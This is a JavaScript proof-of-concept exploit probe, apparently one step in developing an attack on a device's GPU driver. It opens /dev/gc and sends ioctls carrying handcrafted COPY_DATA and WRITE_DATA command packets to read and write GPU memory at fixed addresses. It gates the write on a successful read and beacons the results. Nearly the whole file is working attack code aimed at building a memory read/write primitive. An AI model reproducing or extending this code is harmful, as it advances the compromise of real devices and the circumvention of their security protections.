// probe312 — corrected COPY_DATA selector fields, then the write.
// Read half: src_sel is bits 0..3 (not 8..11 as probe311 assumed), so a
// memory-source -> register-destination copy is ctrl = 1 | (1<<20) = 0x00100001.
// Reads queue0 ring dword 0 at the confirmed VA 0xf800044000.
// If that works, the write half runs: WRITE_DATA (count=5) NOPs into the
// *idle* queue1 ring at 0xf80024c000 + 0x40000 = 0xf80028c000, then reads it
// back. That avoids touching queue0's live stream.
//   readOk=1, pt=0x80000000 -> GPU memory read AND write confirmed
//   readOk=0                 -> copy had no effect (no crash, no write attempted)
//   crash during read        -> selector encoding still wrong
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const RD_LO = 0x00044000, RD_HI = 0x000000f8;       // 0xf800044000 queue0 ring
const WR_LO = 0x0028c000, WR_HI = 0x000000f8;       // 0xf80028c000 queue1 slack
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let fr1 = -2, rd1 = -2, pt1 = 0, wfr = -2, closer = -2, fr2 = -2, rd2 = -2, pt2 = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function read_frame(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100001); // src_sel=1 (bits 0..3) memory, dst_sel=0, confirm
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function write_frame(lo, hi) {
  zero(F);
  write32(F + 0x30, 0xc0021000); // 4-dword NOP absorbs forced dw3
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0053700); // WRITE_DATA count=5
  write32(F + 0x08, 0x80000800); // driver's control word
  write32(F + 0x0c, lo);
  write32(F + 0x10, hi);
  write32(F + 0x14, 0x80000000); // NOP so a stray fetch is harmless
  write32(F + 0x18, 0x80000000);
  write32(F + 0x1c, 0x00000000); // forced third data dword
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    read_frame(RD_LO, RD_HI);
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  write_frame(WR_LO, WR_HI);
  const calls = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
                 { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  read_frame(WR_LO, WR_HI);
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy1' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    fr1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    rd1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    pt1 = Number((u64(ro) >> 8n) & 0xffffffffn);
    // Gate: only attempt the risky write if the memory read demonstrably worked.
    return pt1 === 0xff00000;
  }
  wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  closer = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  fr2 = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  rd2 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  pt2 = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P312', `fd=${fd}|copy0=${fr1}|read0=${rd1}|pt0=${h(pt1)}|write=${wfr}|close=${closer}|copy1=${fr2}|read1=${rd2}|pt1=${h(pt2)}|e${e}`);
}
